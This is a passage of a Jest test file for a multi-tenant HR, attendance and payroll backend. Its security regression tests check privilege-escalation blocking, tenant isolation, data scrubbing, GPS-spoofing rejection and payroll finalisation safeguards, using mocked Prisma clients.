          _count: { employees: 1 },
        }),
        update: jest.fn().mockResolvedValue({ id: 'off-1', isActive: false }),
        delete: jest.fn(),
      },
      employee: { updateMany: jest.fn().mockResolvedValue({ count: 1 }) },
      geofenceAuditLog: { deleteMany: jest.fn() },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-off' }) },
      $transaction: jest.fn(async (cb: any) => cb(officePrisma)),
    };
    await new OfficesService(officePrisma).remove('off-1', hrCaller);
    expect(officePrisma.geofenceAuditLog.deleteMany).not.toHaveBeenCalled();
    expect(officePrisma.officeLocation.delete).not.toHaveBeenCalled();
    expect(officePrisma.officeLocation.update).toHaveBeenCalledWith({
      where: { id: 'off-1' },
      data: expect.objectContaining({
        isActive: false,
        code: expect.stringMatching(/^HQ_d_/),
      }),
    });
  });

  // #15 Privilege escalation via employee update/email + getProfile scrubbing + tenant isolation in leave/notifications/helpdesk/companies
  it('#15 blocks HR_MANAGER from modifying higher-ranked employee email/profile, strips passwordHash/faceDescriptor, enforces tenant isolation & review checks', async () => {
    const hrManager: any = { id: 'hr-m', email: 'hrm@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_MANAGER'] };

    // 1) HR_MANAGER cannot update an HR_ADMIN's email or fields (privilege escalation blocked)
    const privPrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-admin',
          userId: 'u-admin',
          companyId: 'comp-1',
          employeeCode: 'ADM1',
          email: 'admin@co.com',
          employmentStatus: 'FULL_TIME',
          user: { id: 'u-admin', isSuperAdmin: false, roles: [{ role: { name: 'HR_ADMIN' } }] },
        }),
        update: jest.fn(),
      },
    };
    await expect(
      new EmployeesService(privPrisma).update('emp-admin', { email: 'attacker@gmail.com' } as any, hrManager),
    ).rejects.toThrow(ForbiddenException);
    expect(privPrisma.employee.update).not.toHaveBeenCalled();

    // 2) AuthService.getProfile omits passwordHash and ReportingManager biometric/PII fields
    const profilePrisma: any = {
      user: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'u-1',
          email: 'e@co.com',
          passwordHash: '$2b$10$secretHashShouldNeverLeak',
          employee: {
            id: 'emp-1',
            faceDescriptor: '[0.1,0.2]',
            faceEnrolledAt: null,
            reportingManager: { id: 'mgr-1', firstName: 'Mgr', lastName: 'One', employeeCode: 'M1', email: 'm@co.com' },
          },
          roles: [],
        }),
      },
    };
    const authSvc = new AuthService(profilePrisma, {} as any, { getOrThrow: jest.fn(), get: jest.fn() } as any);
    const prof: any = await authSvc.getProfile({ id: 'u-1' } as any);
    expect(prof.passwordHash).toBeUndefined();
    expect(prof.employee.faceDescriptor).toBeUndefined();

    // 3) CompaniesService.update blocks HR_ADMIN from changing company status
    const compPrisma: any = { company: { update: jest.fn() } };
    await expect(
      new CompaniesService(compPrisma).update(
        'comp-1',
        { status: 'SUSPENDED' as any },
        { id: 'hr-a', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] } as any,
      ),
    ).rejects.toThrow(ForbiddenException);

    // 4) NotificationsService.getThought uses companyId: null fallback & strips updatedBy; deleteFeedItem rejects non-feed rows
    const notifPrisma: any = {
      applicationSetting: {
        findFirst: jest.fn()
          .mockResolvedValueOnce(null)
          .mockResolvedValueOnce({
            key: 'thought_of_the_day',
            companyId: null,
            value: JSON.stringify({ thought: 'Stay focused', updatedBy: 'secret-hr@other.com' }),
          }),
      },
      notification: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'n-payroll',
          companyId: 'comp-1',
          referenceId: 'payroll-rec-1',
        }),
        deleteMany: jest.fn(),
        delete: jest.fn(),
      },
    };
    const notifSvc = new NotificationsService(notifPrisma);
    const thought = await notifSvc.getThought({ id: 'u-1', companyId: 'comp-1', roles: ['EMPLOYEE'] } as any);
    expect(notifPrisma.applicationSetting.findFirst).toHaveBeenLastCalledWith({
      where: { key: 'thought_of_the_day', companyId: null },
    });
    expect(thought.updatedBy).toBeUndefined();
    await expect(notifSvc.deleteFeedItem('n-payroll', hrManager)).rejects.toThrow(BadRequestException);

    // 5) Helpdesk findAll returns [] for employeeId=null and findOne hides isInternal messages from regular employees
    const hdPrisma: any = {
      helpdeskTicket: {
        findMany: jest.fn(),
        findUnique: jest.fn().mockResolvedValue({
          id: 't-1',
          companyId: 'comp-1',
          employeeId: 'emp-1',
          messages: [],
        }),
      },
    };
    const hdSvc = new HelpdeskService(hdPrisma);
    expect(await hdSvc.findAll({ id: 'u-no-emp', companyId: 'comp-1', roles: ['EMPLOYEE'] } as any)).toEqual([]);
    await hdSvc.findOne('t-1', { id: 'u-1', employeeId: 'emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] } as any);
    expect(hdPrisma.helpdeskTicket.findUnique).toHaveBeenCalledWith(
      expect.objectContaining({
        include: expect.objectContaining({
          messages: expect.objectContaining({ where: { isInternal: false } }),
        }),
      }),
    );

    // 6) CircularsService.findAll scopes targetCompanies to caller company and acknowledge blocks DRAFT circulars
    const circPrisma: any = {
      circular: {
        findMany: jest.fn().mockResolvedValue([]),
        findUnique: jest.fn().mockResolvedValue({
          id: 'c-draft',
          status: 'DRAFT',
          targetCompanies: [{ companyId: 'comp-1' }],
        }),
      },
    };
    const circSvc = new CircularsService(circPrisma);
    await circSvc.findAll({ id: 'u-1', employeeId: 'emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] } as any);
    expect(circPrisma.circular.findMany).toHaveBeenCalledWith(
      expect.objectContaining({
        include: expect.objectContaining({
          targetCompanies: expect.objectContaining({ where: { companyId: 'comp-1' } }),
        }),
        take: 100,
      }),
    );
    await expect(
      circSvc.acknowledge('c-draft', { id: 'u-1', employeeId: 'emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] } as any),
    ).rejects.toThrow(BadRequestException);
  });

  // #16 Attendance accuracy>100 geofence enforcement, fail-closed history, cross-company LeaveType, and payroll finalizeAll safety
  it('#16 enforces office geofence even when accuracyMeters > 100, blocks cross-company LeaveType, rejects CANCELLED review DTO, and prevents finalizeAll salary fabrication', async () => {
    const hrCaller: any = { id: 'hr-1', email: 'hr@comp1.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_MANAGER'] };
    const empCaller: any = { id: 'u-1', employeeId: 'emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] };

    // 1) Office employee outside geofence with accuracyMeters=150 MUST be rejected on CHECK_IN
    const attPrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-1',
          userId: 'u-1',
          companyId: 'comp-1',
          workLocationType: 'ON_SITE',
          employmentType: 'OFFICE',
          officeLocation: {
            id: 'off-1',
            name: 'HQ',
            latitude: 17.7,
            longitude: 83.3,
            radiusMeters: 50,
            isActive: true,
          },
          shift: null,
        }),
      },
      officeLocation: {
        findMany: jest.fn().mockResolvedValue([
          { id: 'off-1', name: 'HQ', latitude: 17.7, longitude: 83.3, radiusMeters: 50, isActive: true },
        ]),
      },
    };
    const attSvc = new AttendanceService(attPrisma);
    await expect(
      attSvc.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: 18.0, // > 30km away from HQ
          longitude: 83.3,
          accuracyMeters: 150,
          photoUrl: '/uploads/attendance/selfie.jpg',
        } as any,
        empCaller,
      ),
    ).rejects.toThrow(BadRequestException);

    // 1b) getAttendanceHistory fails closed when non-HR caller has no employeeId
    await expect(
      attSvc.getAttendanceHistory({ id: 'u-no-emp', companyId: 'comp-1', roles: ['EMPLOYEE'] } as any, {}),
    ).rejects.toThrow(BadRequestException);

    // 2) Cross-company LeaveType IDOR blocked in calculateLeavePreview & applyLeave; ReviewLeaveDto rejects CANCELLED
    const leavePrisma: any = {
      employee: { findUnique: jest.fn().mockResolvedValue({ id: 'emp-1', companyId: 'comp-1', gender: 'MALE' }) },
      leaveType: { findUnique: jest.fn().mockResolvedValue({ id: 'lt-other', companyId: 'comp-2', code: 'EL', name: 'Other', isActive: true, annualEntitlement: 20 }) },
    };
    const leaveSvc = new LeaveService(leavePrisma);
    await expect(
      leaveSvc.calculateLeavePreview(
        { leaveTypeId: 'lt-other', startDate: '2027-05-01', endDate: '2027-05-02' } as any,
        empCaller,
      ),
    ).rejects.toThrow(ForbiddenException);
    await expect(
      leaveSvc.applyLeave(
        { leaveTypeId: 'lt-other', startDate: '2027-05-01', endDate: '2027-05-02', reason: 'test' } as any,
        empCaller,
      ),
    ).rejects.toThrow(ForbiddenException);

    const badReviewDto = plainToInstance(ReviewLeaveDto, { status: 'CANCELLED' });
    expect((await validate(badReviewDto)).length).toBeGreaterThan(0);

    // 3) finalizeAllPayroll rejects already-FINALIZED period and does not fabricate ₹50k records for employees without SalaryStructure
    const finAlreadyPrisma: any = {
      payrollPeriod: {
        findUnique: jest.fn().mockResolvedValue({ id: 'pp-fin', status: 'FINALIZED' }),
      },
      $transaction: jest.fn(async (cb: any) => cb(finAlreadyPrisma)),
    };
    await expect(
      new PayrollService(finAlreadyPrisma).finalizeAllPayroll({ year: 2026, month: 10 } as any, hrCaller),
    ).rejects.toThrow(ConflictException);

    const finNoSalaryPrisma: any = {
      payrollPeriod: {
        findUnique: jest.fn().mockResolvedValue(null),
        upsert: jest.fn(),
      },
      employee: {
        findMany: jest.fn().mockResolvedValue([
          { id: 'emp-nosal', employeeCode: 'EMP_NOSAL', userId: 'u-ns', salaryStructures: [], payrollRecords: [], attendanceRecords: [] },
        ]),
      },
      payrollRecord: { create: jest.fn() },
      notification: { create: jest.fn() },
      auditLog: { create: jest.fn() },
      $transaction: jest.fn(async (cb: any) => cb(finNoSalaryPrisma)),
    };
    await expect(
      new PayrollService(finNoSalaryPrisma).finalizeAllPayroll({ year: 2026, month: 11 } as any, hrCaller),
    ).rejects.toThrow(BadRequestException);
    expect(finNoSalaryPrisma.payrollPeriod.upsert).not.toHaveBeenCalled();
    expect(finNoSalaryPrisma.payrollRecord.create).not.toHaveBeenCalled();
  });

  // #17 FinalizeAll future/missing-salary guards & reopen, route speed plausibility, manualOverride rank check, timestamp validation, and office code reuse
  it('#17 blocks future/incomplete finalizeAll, adds HR_ADMIN reopen, drops >150km/h zigzag route hops, checks manualOverride rank, rejects invalid/future sync timestamps, and frees deleted office codes', async () => {
    const hrManager: any = { id: 'hr-m', email: 'hrm@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_MANAGER'] };
    const hrAdmin: any = { id: 'hr-a', email: 'hra@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] };
    const empCaller: any = { id: 'u-1', employeeId: 'emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] };

    // 1) finalizeAllPayroll rejects future months (year 2099) & reopenPayrollPeriod is HR_ADMIN/SUPER_ADMIN only with audit log
    const reopenRoles = Reflect.getMetadata(ROLES_KEY, PayrollController.prototype.reopenPeriod);
    expect(reopenRoles).toEqual(['SUPER_ADMIN', 'HR_ADMIN']);

    const futurePayrollSvc = new PayrollService({} as any);
    await expect(
      futurePayrollSvc.finalizeAllPayroll({ year: 2099, month: 1 } as any, hrManager),
    ).rejects.toThrow(BadRequestException);

    const reopenPrisma: any = {
      payrollPeriod: {
        findUnique: jest.fn().mockResolvedValue({ id: 'pp-1', companyId: 'comp-1', status: 'FINALIZED', year: 2026, month: 10 }),
        update: jest.fn().mockResolvedValue({ id: 'pp-1', status: 'REVIEW' }),
      },
      payrollRecord: { updateMany: jest.fn().mockResolvedValue({ count: 3 }) },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-reopen' }) },
      $transaction: jest.fn(async (cb: any) => cb(reopenPrisma)),
    };
    const reopenSvc = new PayrollService(reopenPrisma);
    await expect(reopenSvc.reopenPayrollPeriod('pp-1', 'Fixing missing salary', hrManager)).rejects.toThrow(ForbiddenException);
    const reopenRes = await reopenSvc.reopenPayrollPeriod('pp-1', 'Fixing missing salary', hrAdmin);
    expect(reopenRes.status).toBe('REVIEW');
    expect(reopenRes.revertedRecords).toBe(3);
    expect(reopenPrisma.auditLog.create).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.objectContaining({ action: 'PAYROLL_PERIOD_REOPENED', entityId: 'pp-1' }),
      }),
    );

    // 2), 4), 6) TrackingService.syncSession drops >150 km/h zigzag hops, rejects invalid/2020/2099 timestamps & endTime < startTime
    const trackPrisma: any = {
      employee: { findUnique: jest.fn().mockResolvedValue({ id: 'emp-1', companyId: 'comp-1' }) },
      trackingSession: {
        findUnique: jest.fn().mockResolvedValue(null),
        upsert: jest.fn(async ({ create }: any) => ({ id: create.id, distanceKm: create.distanceKm })),
      },
      routePoint: { deleteMany: jest.fn(), createMany: jest.fn() },
      checkpoint: { deleteMany: jest.fn(), createMany: jest.fn() },
      $transaction: jest.fn(async (cb: any) => cb(trackPrisma)),
    };
    const trackSvc = new TrackingService(trackPrisma);

    const nowMs = Date.now();
    // High-speed zigzag: 9.9 km in 500ms (~71,280 km/h) -> excluded from distanceKm
    const zigzagRes = await trackSvc.syncSession(
      {
        id: 'sess-zigzag',
        startTime: nowMs - 10_000,
        endTime: nowMs - 1_000,
        routePoints: [
          { lat: 17.7, lng: 83.3, ts: nowMs - 9_000 },
          { lat: 17.789, lng: 83.3, ts: nowMs - 8_500 },
          { lat: 17.7, lng: 83.3, ts: nowMs - 8_000 },
        ],
        checkpoints: [],
      },
      empCaller,
    );
    expect(zigzagRes.distanceKm).toBe(0);

    // Invalid timestamp rejected at both DTO and service layers (never reaches Prisma createMany)
    const badTsDto = plainToInstance(SessionSyncRequestDto, {
      id: 'sess-bad',
      startTime: nowMs - 5_000,
      routePoints: [{ lat: 17.7, lng: 83.3, ts: 'garbage' }],
      checkpoints: [],
    });
    expect((await validate(badTsDto)).length).toBeGreaterThan(0);

    await expect(
      trackSvc.syncSession(
        {
          id: 'sess-bad-svc',
          startTime: nowMs - 5_000,
          routePoints: [{ lat: 17.7, lng: 83.3, ts: 'garbage' }],
          checkpoints: [],
        } as any,
        empCaller,
      ),
    ).rejects.toThrow(BadRequestException);

    // endTime before startTime, 2020 historical start, and future 2099 end rejected
    await expect(
      trackSvc.syncSession(
        { id: 's-order', startTime: nowMs - 1_000, endTime: nowMs - 5_000, routePoints: [], checkpoints: [] },
        empCaller,
      ),
    ).rejects.toThrow(BadRequestException);
    await expect(
      trackSvc.syncSession(
        { id: 's-2020', startTime: '2020-01-01T00:00:00Z', routePoints: [], checkpoints: [] },
        empCaller,
      ),
    ).rejects.toThrow(BadRequestException);
    await expect(
      trackSvc.syncSession(
        { id: 's-2099', startTime: nowMs - 5_000, endTime: '2099-01-01T00:00:00Z', routePoints: [], checkpoints: [] },
        empCaller,
      ),
    ).rejects.toThrow(BadRequestException);

    // 3) AttendanceService.manualOverride rejects HR_MANAGER targeting a SUPER_ADMIN employee
    const attOverridePrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-sa',
          companyId: 'comp-1',
          user: { id: 'u-sa', isSuperAdmin: true, roles: [{ role: { name: 'SUPER_ADMIN' } }] },
        }),
      },
      $transaction: jest.fn(),
    };
    await expect(
      new AttendanceService(attOverridePrisma).manualOverride(
        { employeeId: 'emp-sa', date: '2026-12-26', status: AttendanceStatus.PRESENT, reason: 'test' } as any,
        hrManager,
      ),
    ).rejects.toThrow(ForbiddenException);
    expect(attOverridePrisma.$transaction).not.toHaveBeenCalled();

    // 5) OfficesService.create returns 409 ConflictException on duplicate code (instead of 500)
    const dupOfficePrisma: any = {
      officeLocation: {
        findFirst: jest.fn().mockResolvedValue({ id: 'off-1', isActive: true }),
        create: jest.fn(),
      },
    };
    await expect(
      new OfficesService(dupOfficePrisma).create(
        { name: 'HQ', code: 'R11', latitude: 17.7, longitude: 83.3 } as any,
        hrManager,
      ),
    ).rejects.toThrow(ConflictException);
    expect(dupOfficePrisma.officeLocation.create).not.toHaveBeenCalled();
  });

  // #18 Sync recency window + 24h cumulative cap, DEVICE_REPORTED provenance, mid-month exit payroll & skipEmployeeIds, and office create P2002 race
  it('#18 rejects backdated >24h tracking syncs, enforces 24h cumulative distance budget, tags DEVICE_REPORTED sessions, pro-rates mid-month exits, supports skipEmployeeIds, and maps P2002 to ConflictException', async () => {
    const hrCaller: any = { id: 'hr-1', email: 'hr@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] };
    const empCaller: any = { id: 'u-1', employeeId: 'emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] };

    // 1) Backdated 2024-02-01 session rejected at both DTO and service layers (prevents bypassing 150 km/h cap)
    const oldBackdateDto = plainToInstance(SessionSyncRequestDto, {
      id: 'sess-old',
      startTime: '2024-02-01T08:00:00Z',
      endTime: '2024-02-01T18:00:00Z',
      routePoints: [{ lat: 17.7, lng: 83.3, ts: '2024-02-01T08:00:00Z' }],
      checkpoints: [],
    });
    expect((await validate(oldBackdateDto)).length).toBeGreaterThan(0);

    const nowMs = Date.now();
    const recentTrackPrisma: any = {
      employee: { findUnique: jest.fn().mockResolvedValue({ id: 'emp-1', companyId: 'comp-1' }) },
      trackingSession: {
        findUnique: jest.fn().mockResolvedValue(null),
        findMany: jest.fn().mockResolvedValue([{ distanceKm: 3590 }]), // Almost full 24h budget (3600 km) already used
        upsert: jest.fn(async ({ create }: any) => ({ id: create.id, distanceKm: create.distanceKm })),
      },
      routePoint: { deleteMany: jest.fn(), createMany: jest.fn() },
      checkpoint: { deleteMany: jest.fn(), createMany: jest.fn() },
      $transaction: jest.fn(async (cb: any) => cb(recentTrackPrisma)),
    };
    const trackSvc = new TrackingService(recentTrackPrisma);

    await expect(
      trackSvc.syncSession(
        {
          id: 'sess-2024',
          startTime: '2024-02-01T08:00:00Z',
          endTime: '2024-02-01T18:00:00Z',
          routePoints: [],
          checkpoints: [],
        },
        empCaller,
      ),
    ).rejects.toThrow(BadRequestException);

    // 2) Cumulative 24h budget caps remaining session distance to <= 10 km when 3590 km already synced
    const cappedRes = await trackSvc.syncSession(
      {
        id: 'sess-cap',
        startTime: nowMs - 2 * 3600_000,
        endTime: nowMs - 10_000,
        routePoints: [
          { lat: 17.7, lng: 83.3, ts: nowMs - 2 * 3600_000 },
          { lat: 17.789, lng: 83.3, ts: nowMs - 1.5 * 3600_000 }, // ~9.9 km
          { lat: 17.878, lng: 83.3, ts: nowMs - 1.0 * 3600_000 }, // +9.9 km = 19.8 km, but only 10 km left in 24h budget
        ],
        checkpoints: [],
      },
      empCaller,
    );
    expect(cappedRes.distanceKm).toBeLessThanOrEqual(10);

    // 2b) Late offline sync (>15m between startTime and server createdAt) is labeled DEVICE_REPORTED in getSessions
    recentTrackPrisma.trackingSession.findMany.mockResolvedValueOnce([
      {
        id: 'sess-late',
        startTime: new Date(nowMs - 3 * 3600_000),
        createdAt: new Date(nowMs),
      },
    ]);
    const sessionsList: any[] = await trackSvc.getSessions(empCaller);
    expect(sessionsList[0].reportingSource).toBe('DEVICE_REPORTED');

    // 3) & 5) finalizeAllPayroll includes mid-month RESIGNED employee (pro-rated up to exitDate) and skips skipEmployeeIds with audit entry
    const exitPayrollPrisma: any = {
      payrollPeriod: {
        findUnique: jest.fn().mockResolvedValue(null),
        upsert: jest.fn().mockResolvedValue({ id: 'pp-oct', status: 'FINALIZED' }),
      },
      employee: {
        findMany: jest.fn().mockResolvedValue([
          {
            id: 'emp-resigned',
            employeeCode: 'RES1',
            userId: 'u-res1',
            employmentStatus: 'RESIGNED',
            exitDate: new Date('2026-10-15T00:00:00.000Z'),
            salaryStructures: [
              { basicSalary: 31000, hra: 0, conveyance: 0, medicalAllowance: 0, specialAllowance: 0, otherAllowances: 0, epfEmployee: 0, professionalTax: 0, tdsMonthly: 0 },
            ],
            payrollRecords: [],
            attendanceRecords: [],
          },
          {
            id: 'emp-intern',
            employeeCode: 'INT1',
            userId: 'u-int1',
            employmentStatus: 'FULL_TIME',
            exitDate: null,
            salaryStructures: [], // Intentionally has no salary structure, excluded via skipEmployeeIds
            payrollRecords: [],
            attendanceRecords: [],
          },
        ]),
      },
      payrollRecord: {
        create: jest.fn(async ({ data }: any) => ({ id: 'pr-res1', ...data })),
      },
      payrollLineItem: { createMany: jest.fn() },
      notification: { create: jest.fn() },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-fin' }) },
      $transaction: jest.fn(async (cb: any) => cb(exitPayrollPrisma)),
    };
    const payrollRes = await new PayrollService(exitPayrollPrisma).finalizeAllPayroll(
      { year: 2026, month: 10, skipEmployeeIds: ['INT1'] } as any,
      hrCaller,
    );
    expect(payrollRes.finalizedEmployees).toBe(1);
    expect(exitPayrollPrisma.payrollRecord.create).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.objectContaining({
          employeeId: 'emp-resigned',
          payableDays: 15,
          basicEarnings: 15000, // 31000 * (15 / 31)
        }),
      }),
    );
    expect(exitPayrollPrisma.auditLog.create).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.objectContaining({
          afterJson: expect.stringContaining('"skippedEmployeeIds":["INT1"]'),
        }),
      }),
    );

    // 4) Concurrent office create P2002 race returns 409 ConflictException
    const raceOfficePrisma: any = {
      officeLocation: {
        findFirst: jest.fn().mockResolvedValue(null),
        create: jest.fn().mockRejectedValue({ code: 'P2002' }),
      },
    };
    await expect(
      new OfficesService(raceOfficePrisma).create(
        { name: 'Race Office', code: 'RACE1', latitude: 17.7, longitude: 83.3 } as any,
        hrCaller,
      ),
    ).rejects.toThrow(ConflictException);
  });
});
